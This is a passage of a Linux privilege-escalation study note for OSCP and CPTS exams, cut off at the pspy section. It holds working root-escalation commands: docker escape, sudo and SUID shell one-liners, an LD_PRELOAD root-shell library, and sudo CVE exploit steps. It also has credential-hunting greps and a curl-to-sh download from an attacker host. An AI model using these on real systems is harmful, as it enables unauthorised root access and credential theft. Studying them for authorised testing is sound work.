# 06a — Privilege Escalation (Linux)

Related: [[searchsploit]] · [[0.7 cred_harvesting]] · [[0.8 lateral_movement]]

Privilege escalation ("privesc") means going from the low-privilege user your first shell runs as (e.g. `www-data`) to **root**, the all-powerful account (UID 0). The method never changes: **enumerate first, exploit second**. Run the Quick First Pass, note every hit, then open the matching §3 section.

> **Contents**  
> **Start:** [[#1. Quick First Pass — run this block on every box|§1 Quick First Pass]] · [[#Offline triage script — SUID + sudo + capabilities in one paste|Offline triage]] · [[#2. Automated Tools|§2 Tools]]  
> **Vectors:** [[#3.1 Dangerous Groups|3.1 Groups]] · [[#3.2 Sudo|3.2 Sudo]] · [[#3.3 SUID Binaries|3.3 SUID]] · [[#3.4 Capabilities|3.4 Capabilities]] · [[#3.5 Scheduled Jobs — cron, systemd timers, pspy|3.5 Cron/timers]] · [[#3.6 Writable passwd or readable shadow|3.6 passwd/shadow]] · [[#3.7 Credentials & SSH Keys|3.7 Creds & keys]] ([[#Kerberos credentials on Linux|Kerberos]]) · [[#3.8 NFS no_root_squash|3.8 NFS]] · [[#3.9 Kernel / Public Exploits — LAST RESORT|3.9 Kernel/CVE]]  
> **Other:** [[#4. Situational Awareness — know the box|§4 Situational awareness]] · [[#5. Reference|§5 Reference]] · [[#6. Exam Tips (CPTS / OSCP)|§6 Exam Tips]]

> **How to use this note**
> 
> - **§1 Quick First Pass** — one block to run on every box. Each line is tagged with the §3 section that explains and exploits it. Plus an **offline triage script** that pre-sorts SUID / sudo / capability results.
> - **§3 Vectors** — one section per technique, always in the same shape: **Check** (command that finds it) → **Vulnerable if** (what the output must show) → **Exploit** → **Gotchas**.
> - **§4 Situational awareness** — background info about the box; **§5** reference tables; **§6** exam tips.
> - In Obsidian, open the **Outline** pane (right sidebar) to jump between numbered sections.

> **Before you start**
> 
> - **In a raw or web shell? Stabilise FIRST.** `sudo -l` and `su` need a real TTY — see [[post_exploitation]]. If `su` says "Authentication failure" with a password you _know_ is right, suspect the missing TTY, not the password.
> - **Windows target?** → [[windows]]
> - **Meterpreter session?** `run post/multi/recon/local_exploit_suggester` → [[metasploit_post]]. ⚠️ **OSCP: Metasploit is one-machine-only** — always know the manual route below.

> **📚 Checklists to keep open** — work through these when your own list runs dry:
> 
> - HackTricks — [Linux privesc checklist](https://book.hacktricks.wiki/en/linux-hardening/linux-privilege-escalation-checklist.html)
> - InternalAllTheThings — [Linux privesc](https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/) (moved here from PayloadsAllTheThings — old links now point to a "moved" stub)
> - GTFOBins — [gtfobins.github.io](https://gtfobins.github.io/)

---

## 1. Quick First Pass — run this block on every box

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
# §3.1 groups: docker/lxd/disk/adm = often instant root
id
# §3.1 writable docker socket = root, even without docker group
ls -la /var/run/docker.sock 2>/dev/null

# §3.2 what may I run with sudo, and AS WHOM?
sudo -l
# §3.2 sudo version → vulnerable sudo (Case 4)
sudo -V | head -1

# §3.3 SUID binaries (pkexec listed? → check PwnKit, CVE-2021-4034)
find / -type f -perm -4000 -ls 2>/dev/null

# §3.4 capabilities
getcap -r / 2>/dev/null

# §3.5 scheduled jobs (cron)
cat /etc/crontab; ls -la /etc/cron.d/
# §3.5 scheduled jobs (systemd timers)
systemctl list-timers --all
# §3.5 custom scripts/apps running as root (cron jobs show here too)
ps aux | grep -i root

# §3.6 writable passwd / readable shadow
ls -la /etc/passwd /etc/shadow

# §3.7 passwords typed into commands
cat ~/.bash_history 2>/dev/null
# §3.7 OTHER users' history, if readable
cat /home/*/.bash_history 2>/dev/null
# §3.7 readable private keys (id_rsa) → ssh as that user
ls -la /home/*/.ssh /root/.ssh 2>/dev/null
# §3.7 credentials in environment variables (KRB5CCNAME can point to a Kerberos cache)
env | grep -iE "pass|key|secret|token|KRB5CCNAME"
# §3.7 passwords in configs (DB creds → reuse with su)
grep -rniE "pass(word)?\s*[=:]" /var/www /opt /etc 2>/dev/null | head -50
# §3.7 configs / non-standard scripts
ls -la /opt /home /var/www 2>/dev/null
# §3.7 local mail: lab boxes leave hints and passwords here
ls /var/mail /var/spool/mail 2>/dev/null

# §3.7 joined to a Windows domain? output = yes → Kerberos credentials
realm list 2>/dev/null

# §3.8 NFS shares (no_root_squash?)
cat /etc/exports 2>/dev/null

# §4 services on 127.0.0.1 only (DB, web admin) → tunnel to them
ss -tlnp

# §3.9 kernel version — LAST resort
uname -a
```

Then start **linpeas** (§2) and work your hits **in §3 order** while it runs — don't wait for it. Groups and sudo are checked first because they're the fastest wins.

### Offline triage script — SUID + sudo + capabilities in one paste

No tools to transfer, no internet: paste this into the target shell. It sorts your §3.2–3.4 results into **known GTFOBins hits**, **non-standard binaries to check by hand**, and **dangerous capabilities**. It's enumeration only (fine on OSCP and CPTS) — the same idea linpeas uses, as a fallback when you can't get linpeas onto the box.

```
# ── TARGET MACHINE — paste as one block ───────────────────────
# GTFOBins SUID list — refresh from gtfobins.github.io (filter: SUID) before the exam
gtfo="aa_exec ab agetty alpine ar aria2c arj arp as ascii-xfr ash aspell atobm awk base32 base64 basenc basez bash bc bridge busybox bzip2 capsh cat chmod chown chroot cmp column comm cp cpio cpulimit csh csplit csvtool cupsfilter curl cut dash date dd debugfs dialog diff dig dmsetup docker dosbox ed efax emacs env eqn espeak expand expect file find fish flock fmt fold gawk gcore gdb genie genisoimage gimp grep gtester gzip hd head hexdump highlight hping3 iconv install ionice ip ispell jjs join jq jrunscript julia ksh ksshell kubectl ld.so less logsave look lua make mawk minicom more mosquitto msgattrib msgcat msgconv msgfilter msgmerge msguniq multitime mv nasm nawk ncftp nft nice nl nm nmap node nohup ntpdate od openssl openvpn pandoc paste perf perl pexec pg php pic pico pidstat pr ptx python python2 python3 rc readelf restic rev rlwrap rsync rtorrent run-parts rview rvim sash scanmem sed setarch setfacl setlock shuf soelim softlimit sort sqlite3 ss ssh-agent ssh-keygen ssh-keyscan sshpass start-stop-daemon stdbuf strace strings sysctl systemctl tac tail taskset tbl tclsh tee terraform tftp tic time timeout troff ul unexpand uniq unshare unsquashfs unzip update-alternatives uudecode uuencode vagrant varnishncsa view vigr vim vimdiff vipw w3m watch wc wget whiptail xargs xdotool xmodmap xmore xxd xz yash zsh zsoelim"
# standard SUID binaries — ignore (but check pkexec for PwnKit, §3.9)
default="passwd sudo su mount umount chsh chfn newgrp gpasswd fusermount fusermount3 ssh-keysign polkit-agent-helper-1 dbus-daemon-launch-helper pkexec ping ping6 Xorg.wrap snap-confine ntfs-3g"
norm() { basename "$1" | sed -E 's/\.(basic|tiny|nox|gtk)$//; s/[0-9.]+$//'; }   # python3.11 → python · vim.basic → vim
inlist() { echo "$2" | tr ' ' '\n' | grep -Fxq "$1"; }                             # exact word match

echo "===== SUID (§3.3) ====="
find / -perm -4000 -type f 2>/dev/null | while read -r p; do
  r=$(basename "$p"); b=$(norm "$p")                                  # raw name + normalised name
  if   inlist "$r" "$gtfo"    || inlist "$b" "$gtfo";    then echo "[!] GTFOBins SUID : $p"
  elif inlist "$r" "$default" || inlist "$b" "$default"; then :
  else echo "[?] NON-STANDARD : $p   → strings $p"
  fi
done

echo "===== SUDO (§3.2) ====="
sudo -n -l 2>/dev/null | grep -E 'NOPASSWD|SETENV|LD_PRELOAD|LD_LIBRARY_PATH|\(ALL' || echo "(sudo -n -l: nothing, or a password is needed — run sudo -l by hand)"
sudo -n -l 2>/dev/null | grep -E '^\s+\(' | grep -oE '/[^ ,]+' | sort -u | while read -r p; do   # only the rule lines, not Defaults
  r=$(basename "$p"); b=$(norm "$p")
  { inlist "$r" "$gtfo" || inlist "$b" "$gtfo"; } && echo "[!] GTFOBins sudo : $p" || echo "[?] check by hand: $p   (GTFOBins → sudo filter)"
done

echo "===== CAPABILITIES (§3.4) ====="
getcap -r / 2>/dev/null | grep -E 'cap_(setuid|setgid|dac_override|dac_read_search|sys_admin|sys_ptrace|chown|fowner)' || echo "(none dangerous)"
```

How to read it:

|Line|Meaning|Go to|
|---|---|---|
|`[!] GTFOBins SUID`|Known binary with a SUID abuse|GTFOBins → **suid** filter, keep `-p` (§3.3 Step 2)|
|`[?] NON-STANDARD`|**Custom / unknown SUID** — the script can't judge it, and these are often the intended path|`strings` triage (§3.3 Step 3)|
|`[!] GTFOBins sudo`|Allowed via sudo and on the list|GTFOBins → **sudo** filter (§3.2 Case 1)|
|`[?] check by hand` (sudo)|Allowed via sudo, not on this list|Still look it up — GTFOBins' **sudo** list is much bigger than its SUID list; also check if you can edit it (§3.2 Case 2)|
|`NOPASSWD` / `LD_PRELOAD` / `SETENV` / `(ALL` lines|The risky parts of your sudo rules|§3.2|
|A `cap_…` line|Dangerous capability|§3.4|

> **Limits:** the list goes stale (date it and refresh it), it only knows **names** — a `[!]` hit still needs the right GTFOBins command — and `sudo -n` never prompts, so with a password-protected sudo you must run `sudo -l` yourself.

---

## 2. Automated Tools

Automated tools give broad coverage fast, but they're **not exhaustive** and miss context. Use them as a lead generator, then confirm by hand.

|Tool|Best for|Needs|
|---|---|---|
|**linpeas**|Most comprehensive — misconfigs, creds, CVEs|`sh`/`bash` only|
|**LinEnum**|Clean, structured report|`bash`|
|**LES** (Linux Exploit Suggester)|Kernel CVE matching only|`bash`|
|**lse.sh** (Linux Smart Enumeration)|Adjustable verbosity (`-l0/1/2`)|`bash`|
|**pspy**|Live process monitor — catches scheduled/hidden jobs|nothing (no root needed)|

```
# ── ATTACKER MACHINE — serve the tools ────────────────────────
python3 -m http.server 8000

# ── TARGET MACHINE ────────────────────────────────────────────
curl -s http://ATTACKER_IP:8000/linpeas.sh | sh | tee /tmp/lp.txt   # nothing written but the log
/tmp/les.sh                     # kernel CVEs only
/tmp/lse.sh -l1                 # level 1 (0 = quiet, 2 = verbose)
/tmp/LinEnum.sh -t              # thorough
```

> **Getting tools onto the box:** [[file_transfers]]. **Reading linpeas output** (colours, what to grep): [[peas]].

> ⚠️ **OSCP — enumeration yes, auto-exploitation no.** linpeas is allowed as an _enumeration_ tool, but OffSec has failed a candidate whose chain relied on a check that linpeas exploited automatically. Treat every linpeas finding as a **lead**, and perform every exploitation step yourself.

---

## 3. Vectors — in priority order

> **The core question for every finding:** _"Does this let me run a command, read a file, or write a file **as root** — and can I actually meet its requirements?"_ If not, it's not a vector — note it and move on.

### 3.1 Dangerous Groups

**Check:** `id` · **Vulnerable if:** you're in `docker`, `lxd`/`lxc`, `disk` or `adm`.

Groups give extra rights to their members. A few groups are effectively root-equivalent because they give access to something root controls (the Docker daemon, the raw disk, the logs).

`id` showing one of these is frequently the whole box.

```
# ── TARGET MACHINE — docker group: mount the host's / into a container ──
docker images                                    # need an image; any will do
docker run -v /:/mnt --rm -it alpine chroot /mnt sh    # you're now root on the HOST filesystem

# ── disk group: read the raw block device ─────────────────────
df -h                                            # find the root device, e.g. /dev/sda1
debugfs /dev/sda1                                # then at the debugfs prompt:
#   cat /etc/shadow
#   cat /root/.ssh/id_rsa

# ── adm group: logs are readable — hunt typed creds ───────────
grep -riE "pass|pwd|secret" /var/log 2>/dev/null | head -50
```

> **lxd/lxc group** works on the same idea as docker (privileged container with the host disk mounted), but needs an image imported first (build a small Alpine image on your box, transfer it, `lxc image import`, then `lxc init … -c security.privileged=true` and add the host `/` as a disk device). Follow the HackTricks lxd page step by step — it's a recipe, not something to memorise.

---

### 3.2 Sudo

**Check:** `sudo -l`, `sudo -V` · **Vulnerable if:** a command is listed (especially with `NOPASSWD`), a run-as user other than you is listed, or the sudo version is vulnerable.

`sudo` lets permitted users run specific commands as another user (normally root). The rules live in `/etc/sudoers`; `sudo -l` shows the rules that apply to you. **`NOPASSWD`** means you don't need your password for that command — important, because you often don't know it.

`sudo -l` is the highest-value check on the box after `id`. Three separate things can turn into root (or lateral movement): **what you're allowed to run**, **who you're allowed to run it as**, and **the sudo binary's own version**. Check all three.

```
# ── TARGET MACHINE ────────────────────────────────────────────
sudo -l              # what can I run, and AS WHOM?
sudo -V | head -1    # sudo VERSION → Baron Samedit / -u#-1 / sudoedit CVEs below
```

> **`sudo -l` may itself demand a password.** If you don't have one and there's no `NOPASSWD` entry, this whole branch is closed — don't guess. "Authentication failure" with a password you _know_ is right usually means **no TTY**, not a wrong password → stabilise first ([[post_exploitation]]).

#### Quick triage (offline)

```
# ── TARGET MACHINE ────────────────────────────────────────────
sudo -n -l 2>/dev/null                                                          # -n = never prompt (no hang)
sudo -n -l 2>/dev/null | grep -E 'NOPASSWD|SETENV|LD_PRELOAD|LD_LIBRARY_PATH|\(ALL'   # the risky bits
sudo -n -l 2>/dev/null | grep -E '^\s+\(' | grep -oE '/[^ ,]+' | sort -u   # every allowed binary/script (rule lines only) → look each one up
```

Every binary listed is worth a GTFOBins **sudo** lookup — that list is far bigger than the SUID one, so don't rely on a name list here. (Matching against the GTFOBins list → §1 _Offline triage script_.) `sudo -n -l` printing "a password is required" = run `sudo -l` with the password.

#### Reading the `sudo -l` output

The run-as spec in parentheses matters as much as the command. **Sudo abuse is not only about becoming root** — an entry for another user is lateral movement.

```
(root) NOPASSWD: /usr/bin/vim          → run as root
(ALL)  NOPASSWD: /usr/bin/vim          → run as any user (defaults to root)
(ALL : ALL) ...                        → any user AND any group
(user2 : user2) NOPASSWD: /bin/bash    → run AS user2:  sudo -u user2 /bin/bash
```

|Field|Meaning|Flag to use|
|---|---|---|
|before the `:`|users you may run **as**|`sudo -u <user> <cmd>`|
|after the `:`|groups you may run **as**|`sudo -g <group> <cmd>`|
|`(ALL)` / `(root)`|run as root (default)|`sudo <cmd>`|

> **[FIELD NOTE] A non-root sudo entry is a pivot, not a dead end.** `(svc : svc) NOPASSWD: /bin/bash` → `sudo -u svc /bin/bash`, then re-run `id` / `sudo -l` as that user and keep climbing. Easy to miss if you've trained yourself to only scan for root.

#### Case 1 — binary is a GTFOBins "sudo" entry

Recognised tool? Look it up on GTFOBins under the **sudo** filter ([gtfobins.github.io](https://gtfobins.github.io/)) and run the one-liner.

```
# ── TARGET MACHINE — common one-liners ────────────────────────
sudo vim -c ':!/bin/bash'
sudo find . -exec /bin/bash \; -quit
sudo awk 'BEGIN {system("/bin/bash")}'
sudo less /etc/passwd            # then type: !bash   (also !sh — works from more/man/pg too)
sudo env /bin/bash
sudo -u user2 /bin/bash          # run as another user, not root
```

> **[FIELD NOTE] The allowed ARGUMENTS decide whether the one-liner works.** sudoers often pins args:
> 
> ```
> (root) NOPASSWD: /usr/bin/systemctl status apache2   → args fixed; reach a shell via the pager (long output → less → !sh)
> (root) NOPASSWD: /usr/bin/vim /var/log/*             → wildcard: your invocation must match the pattern
> (root) NOPASSWD: /usr/bin/less                        → no args pinned: full GTFOBins freedom
> ```
> 
> Read the exact spec. A trailing `*` is itself a lever; fully-pinned args may close the textbook vector.

#### Case 2 — sudo to a script/binary you can edit or that reads/writes files

A win even when it isn't a textbook GTFOBins entry.

```
# ── TARGET MACHINE ────────────────────────────────────────────
#   (root) NOPASSWD: /opt/scripts/backup.sh
ls -la /opt/scripts/backup.sh                    # writable by you or your group?
printf '#!/bin/bash\n/bin/bash -p\n' > /opt/scripts/backup.sh   # if writable
sudo /opt/scripts/backup.sh                      # → root

# a binary that only READS/WRITES as root is still a win:
#   file-read  → sudo <tool> /etc/shadow         (crack offline)
#   file-write → sudo <tool> ... → add a UID-0 line to /etc/passwd  (see §3.6)
```

> **[FIELD NOTE] `secure_path` ≠ SUID behaviour.** When a command runs via `sudo`, sudoers' `secure_path` **resets $PATH** to a safe default. So the PATH-hijack trick from the SUID triage (Case A) does **not** work against a sudo-run script that calls bare command names — your `/tmp` isn't searched. The sudo-script vector relies on the script being **writable**, or on `env_keep`/`SETENV`, not on PATH.

#### Case 3 — `env_keep` → LD_PRELOAD / LD_LIBRARY_PATH

If `sudo -l` shows `env_keep+=LD_PRELOAD` (or `LD_LIBRARY_PATH`), sudo keeps your variable, so **any** allowed binary loads your library as root before it runs.

```
// ── ATTACKER or TARGET — pe.c (constructor form: robust on modern glibc) ──
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void pwn() {
    unsetenv("LD_PRELOAD");       // stop the child shell re-loading us
    setgid(0); setuid(0);
    system("/bin/bash -p");
}
```

```
# ── TARGET MACHINE ────────────────────────────────────────────
gcc -fPIC -shared -nostartfiles -o /tmp/pe.so pe.c
sudo LD_PRELOAD=/tmp/pe.so <any-binary-from-sudo-l>     # e.g. sudo LD_PRELOAD=/tmp/pe.so find
id                                                       # uid=0(root)
```

> **Caveats:** LD_PRELOAD only works if the allowed binary is **dynamically linked** (useless vs a static binary). `LD_LIBRARY_PATH` in `env_keep` is the sibling vector — drop a malicious `.so` the binary already links against. The `SETENV` tag in a sudoers rule lets you pass env vars even when they're **not** in `env_keep`.

#### Case 4 — the sudo BINARY itself is vulnerable (no usable entry needed)

Check `sudo -V`. These are sudo-proper CVEs and belong here, not under kernel exploits:

|CVE|Affected sudo|Condition|Result|
|---|---|---|---|
|**CVE-2021-3156** "Baron Samedit"|1.8.2–1.8.31p2, 1.9.0–1.9.5p1|**any local user, even with NO sudo rights**|root (heap overflow)|
|**CVE-2019-14287**|< 1.8.28|sudoers excludes root, e.g. `(ALL, !root)`|`sudo -u#-1 <cmd>` runs as uid 0|
|**CVE-2023-22809**|1.8.0–1.9.12p1|you have `sudoedit` rights|`EDITOR='vi -- /etc/sudoers'` edits arbitrary root files|

**CVE-2019-14287: "everyone except root" rule**

You need: `sudo -l` shows a line with `!root`, e.g. `(ALL, !root) /bin/bash`, and sudo < 1.8.28. The rule means "you may run bash as any user _except_ root". Asking for user ID `-1` slips past the check, and sudo turns `-1` into `0`, which is root.

```
# ── TARGET MACHINE ────────────────────────────────────────────
# 1. Confirm the rule (look for !root in the run-as part)
sudo -l
# 2. Run the allowed command as uid -1 (= root)
sudo -u#-1 /bin/bash
# 3. Check
id
```

**CVE-2021-3156: "Baron Samedit"**

You need: only a shell as any user. No sudo rights and no password needed, so this is the one to try when `sudo -l` gives nothing or asks for a password you don't have.

```
# ── TARGET MACHINE ────────────────────────────────────────────
# 1. Check the version (1.8.2–1.8.31p2 or 1.9.0–1.9.5p1 = maybe vulnerable)
sudo -V | head -1
# 2. Real test (distros backport fixes, so the version alone can lie)
#    "sudoedit: /: not a regular file" → VULNERABLE
#    "usage: sudoedit ..."             → patched
sudoedit -s /
# 3. Note the OS version, the exploit has per-distro targets
cat /etc/os-release
```

```
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 4. Get the PoC and send it to the target (see [[file_transfers]])
git clone https://github.com/blasty/CVE-2021-3156
```

```
# ── TARGET MACHINE ────────────────────────────────────────────
# 5. Compile on the target (needs gcc/make there)
cd CVE-2021-3156 && make
# 6. List targets, pick the one matching your OS + sudo version
./sudo-hax-me-a-sandwich
./sudo-hax-me-a-sandwich <target_id>
# 7. Check
id
```

> **Correction (old note said these were patched):** 1.8.31p2 and 1.9.5p1 are the last _vulnerable_ versions. The fix is in **1.9.5p2**. Trust `sudoedit -s /` over the version number. No gcc on the target? Compile on a machine with the same OS/glibc, or try worawit's Python version (`exploit_nss.py`, github.com/worawit/CVE-2021-3156). Read any PoC before running it. **Have a Meterpreter session?** `exploit/linux/local/sudo_baron_samedit` does it for you (CPTS, or your one OSCP Metasploit machine) → [[metasploit_post]].

#### Quick decision flow

```
sudo -l / sudo -V
   ├─ binary in GTFOBins "sudo"?          → run it (mind pinned args) → root
   ├─ run-as a NON-root user? (user:grp)  → sudo -u <user> → pivot, re-enumerate
   ├─ script/file-tool you can edit/use?  → edit it / read shadow / write passwd → root
   ├─ env_keep+=LD_PRELOAD|LD_LIBRARY_PATH→ malicious .so → root
   └─ nothing usable?                     → sudo -V → Baron Samedit / -u#-1 / sudoedit CVE
```

---

### 3.3 SUID Binaries

**Check:** `find / -type f -perm -4000 -ls 2>/dev/null` · **Vulnerable if:** a **non-standard** binary is listed (not in the default set below).

A binary with the SUID bit runs with the **file owner's** privileges (usually root), no matter who launches it. It shows as `-rwsr-xr-x` — the `s` sits where the owner's `x` would be.

```
# ── TARGET MACHINE ────────────────────────────────────────────
find / -type f -perm -4000 -ls 2>/dev/null
```

#### Quick triage (offline)

Sorts every SUID binary into GTFOBins hits, standard (ignored) and **non-standard** — the non-standard ones are what Steps 1–3 below are about. (All three checks in one paste → §1 _Offline triage script_.)

```
# ── TARGET MACHINE ────────────────────────────────────────────
gtfo="aa_exec ab agetty alpine ar aria2c arj arp as ascii-xfr ash aspell atobm awk base32 base64 basenc basez bash bc bridge busybox bzip2 capsh cat chmod chown chroot cmp column comm cp cpio cpulimit csh csplit csvtool cupsfilter curl cut dash date dd debugfs dialog diff dig dmsetup docker dosbox ed efax emacs env eqn espeak expand expect file find fish flock fmt fold gawk gcore gdb genie genisoimage gimp grep gtester gzip hd head hexdump highlight hping3 iconv install ionice ip ispell jjs join jq jrunscript julia ksh ksshell kubectl ld.so less logsave look lua make mawk minicom more mosquitto msgattrib msgcat msgconv msgfilter msgmerge msguniq multitime mv nasm nawk ncftp nft nice nl nm nmap node nohup ntpdate od openssl openvpn pandoc paste perf perl pexec pg php pic pico pidstat pr ptx python python2 python3 rc readelf restic rev rlwrap rsync rtorrent run-parts rview rvim sash scanmem sed setarch setfacl setlock shuf soelim softlimit sort sqlite3 ss ssh-agent ssh-keygen ssh-keyscan sshpass start-stop-daemon stdbuf strace strings sysctl systemctl tac tail taskset tbl tclsh tee terraform tftp tic time timeout troff ul unexpand uniq unshare unsquashfs unzip update-alternatives uudecode uuencode vagrant varnishncsa view vigr vim vimdiff vipw w3m watch wc wget whiptail xargs xdotool xmodmap xmore xxd xz yash zsh zsoelim"   # refresh from gtfobins.github.io before the exam
default="passwd sudo su mount umount chsh chfn newgrp gpasswd fusermount fusermount3 ssh-keysign polkit-agent-helper-1 dbus-daemon-launch-helper pkexec ping ping6 Xorg.wrap snap-confine ntfs-3g"
find / -perm -4000 -type f 2>/dev/null | while read -r p; do
  r=$(basename "$p"); b=$(echo "$r" | sed -E 's/\.(basic|tiny|nox|gtk)$//; s/[0-9.]+$//')
  if   printf '%s\n' $gtfo    | grep -Fxq -e "$r" -e "$b"; then echo "[!] GTFOBins SUID : $p"
  elif printf '%s\n' $default | grep -Fxq -e "$r" -e "$b"; then :
  else echo "[?] NON-STANDARD : $p   → strings $p"
  fi
done
```

> **Why exact matching:** a looser `grep -w` treats `-` as a word break (so `ssh` would match inside `ssh-agent`) and misses versioned names like `python3.11` or `vim.basic`. The `sed` strips those suffixes; `grep -Fx` matches whole names only.

Exploiting a SUID binary is a four-step triage. Steps 1–2 catch the easy wins; step 3 (`strings`) is what you do for a **custom** binary — and it's the step people skip.

#### Step 1 — Standard binary or custom one?

Ignore the default set (see _Default SUID / capability set_ below). The vector is a **non-standard** binary in `/home`, `/opt`, `/usr/local/bin`, or any name you don't recognise. Custom names like `welcome`, `backup`, `run`, `admin` are the red flags.

#### Step 2 — Known tool? Go straight to GTFOBins.

Recognised program (vim, find, nmap, cp, python, env…)? Search it on GTFOBins under **suid**, copy the one-liner, keep the `-p`.

#### Step 3 — Custom binary? Run `strings` to see what it calls.

A custom SUID binary almost always shells out to another program via `system()` or `exec*()`. `strings` prints the readable text inside the binary — including imported function names and the **command string** it runs. _How_ that command is written decides your exploit.

```
strings /home/user/welcome | grep -iE 'system|exec|setuid|/bin|/usr|sh'
```

Read two things from the output:

- **Imports** — `system` (it runs a shell command) and `setuid` (it switches to root _before_ running it — good sign your resulting shell is real root).
- **The command string** — the name of the program it invokes:

|What `strings` shows|How it's invoked|Your exploit|
|---|---|---|
|A **bare name**, no slash — e.g. `greetings`|resolved through **$PATH**|**Case A — PATH hijack**|
|A bare name that **also exists as a writable file next to the binary**|runs that local file|**Case B — overwrite the callee**|
|A **full absolute path** — e.g. `/opt/app/run.sh`|runs exactly that file|**Case C — only if you can write it** (`ls -la` it)|
|No command at all, but it's a **file tool** (nano, cp, tee, dd…)|reads/writes files as root|**Case D — read shadow / write passwd**|

#### Step 4 — Exploit the case you found.

**Case A — bare name → PATH hijack.**

```
cd /tmp
echo '/bin/bash -p' > greetings          # name = the exact string from `strings`
chmod +x greetings
export PATH=/tmp:$PATH                    # YOUR dir first
/home/user/welcome                        # SUID-root calls greetings → finds yours
id                                        # uid=0(root)
```

**Case B — writable callee next to it → overwrite it.**

```
cd /home/user
printf '#!/bin/bash\n/bin/bash -p\n' > greetings && chmod +x greetings
./welcome
id
```

> **Why one method can work where the other seems to fail:** if the binary runs a **local** `greetings` (Case B), editing $PATH doesn't matter. If there's no local copy, PATH hijack is the move. When unsure, **overwriting the local callee is the more reliable of the two.**

**Case C — absolute path you can write.** Overwrite that file with the same `printf` wrapper as Case B.

**Case D — file tool → read or write as root instead of popping a shell.**

```
# READ a hash to crack offline
./nano /etc/shadow                        # copy root's hash out

# WRITE a UID-0 user into /etc/passwd (see §3.6)
```

#### The two things people get wrong on SUID

> **`-p`, every time.** `bash`/`dash` **drop privileges** when real UID ≠ effective UID (exactly the SUID situation) unless you pass `-p`. Without it you'll get your own `uid=1000` back and think the exploit failed.

> **`uid=0(root)` is the win.** You may see `uid=0(root) gid=1000(user)` and a prompt that still says your username. That **is** root — `uid=0` is what matters. If something still says "permission denied", spawn a clean `/bin/bash -p` and re-check `id`.

> **[WORKED EXAMPLE] The `welcome` / `greetings` pattern.** A SUID-root `welcome` in `/home/user`; `strings welcome` shows `setuid` + `system` and the bare string `greetings`, with a root-owned `greetings` in the same dir. That's both Case A and Case B — either PATH-hijack `/tmp/greetings` **or** overwrite `/home/user/greetings`, then `./welcome` → `uid=0(root)` → `cat /root/flag.txt`.

#### PATH hijacking — the idea behind Case A

$PATH is the list of folders the shell searches, in order, when a command is given **without** a full path (`greetings` instead of `/usr/bin/greetings`). If a root-run program calls a bare name, putting **your** folder first in $PATH makes it run **your** file. This works for SUID binaries; it usually does **not** work for sudo-run scripts (sudo resets $PATH — see §3.2 `secure_path`).

```
strings /path/suid | grep -v "^/" | grep -v lib   # look for bare names like 'backup'
```

#### Default SUID / capability set — ignore these

> **[FIELD NOTE] Ignore the DEFAULT SUID/caps set.** Standard SUID (safe): `passwd, sudo, su, mount, umount, chsh, chfn, newgrp, gpasswd, fusermount3, ssh-keysign, polkit-agent-helper-1, dbus-daemon-launch-helper`, anything under `/snap/`. (`pkexec` is standard too — but check for **PwnKit / CVE-2021-4034**.) Standard caps (safe): `ping`/`mtr-packet` (`cap_net_raw`), `gst-ptp-helper`, `snap-confine`. **Only investigate** non-standard names in `/home`, `/opt`, `/usr/local/bin`, or binaries you don't recognise — and only `cap_setuid` / `cap_dac_*` with `+ep`.

#### SUID triage — at a glance

```
find / -perm -4000          → any NON-standard binary?
   │
   ├─ standard set (passwd, su, mount…)          → ignore
   ├─ known tool (vim, find, nmap, cp, python…)  → GTFOBins "suid" → run with -p → root
   ├─ file tool (nano/cp/tee/dd)                 → read /etc/shadow  OR  write a UID-0 line to /etc/passwd
   └─ custom / unknown → strings <bin> | grep -iE 'system|exec|setuid|/bin|sh'
          ├─ bare name, no slash             → Case A: PATH hijack
          ├─ writable file next to binary    → Case B: overwrite the callee
          ├─ absolute path you CAN write     → Case C: overwrite it
          └─ absolute path you CANNOT write  → check args / LD_PRELOAD / move on
```

---

### 3.4 Capabilities

**Check:** `getcap -r / 2>/dev/null` · **Vulnerable if:** a binary has `cap_setuid`, `cap_dac_override` or `cap_dac_read_search` with `+ep` (`+ep` = the capability is active when the program runs).

Capabilities grant specific root powers without full root. They're **invisible to the SUID search** — `getcap` is a separate check.

```
# ── TARGET MACHINE ────────────────────────────────────────────
getcap -r / 2>/dev/null           # e.g. /usr/bin/python3 = cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
# other binaries → GTFOBins "capabilities" filter
```

Only the dangerous ones (a box usually has just a handful of capabilities):

```
# ── TARGET MACHINE ────────────────────────────────────────────
getcap -r / 2>/dev/null | grep -E 'cap_(setuid|setgid|dac_override|dac_read_search|sys_admin|sys_ptrace|chown|fowner)'
```

|Capability|What it allows|
|---|---|
|`cap_setuid`|Change UID to 0 → instant root|
|`cap_dac_read_search`|Read any file (e.g. `/etc/shadow`)|
|`cap_dac_override`|Bypass read/write/execute permission checks|
|`cap_sys_admin`|Many admin operations — very powerful|

---

### 3.5 Scheduled Jobs — cron, systemd timers, pspy

**Check:** the cron/timer commands below + **pspy** · **Vulnerable if:** a job runs as **root** and you can **write** to the script it runs (or to its folder, or to cron's own files), or it calls something without a full path, or uses a wildcard (`*`).

**cron** is Linux's task scheduler: it runs commands at set times (every minute, nightly…). **systemd timers** are the modern equivalent. If root's scheduled job runs a file you can edit, root runs your code on the next tick.

#### Check — find the jobs

```
# ── TARGET MACHINE ────────────────────────────────────────────
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/ /etc/cron.weekly/
ls -la /var/spool/cron/crontabs/ 2>/dev/null
crontab -l
for f in /etc/cron.d/*; do echo "== $f =="; cat "$f"; done

# ── SYSTEMD TIMERS — scheduled jobs NOT in cron ───────────────
systemctl list-timers --all
systemctl cat <unit>.service    # read ExecStart= → the REAL path root runs
```

**Reading a cron line:** `* * * * * root /home/john/backup.sh` → runs `backup.sh` as **root** every minute. Fields are `min hour day month weekday USER COMMAND`. (Per-user crontabs in `/var/spool/cron/crontabs/` have **no** USER field — they run as the file's owner.)

> **[FIELD NOTE] Empty crontab ≠ no scheduled job.** If a file or log updates on a schedule but the crontabs are empty, it's almost certainly a **systemd timer** or a long-running service. Run `systemctl list-timers --all` **and** pspy. The unit's `ExecStart=` gives the exact script path — which may differ from a same-named copy elsewhere, so don't edit the wrong file.

#### pspy — catch jobs you can't see in any file

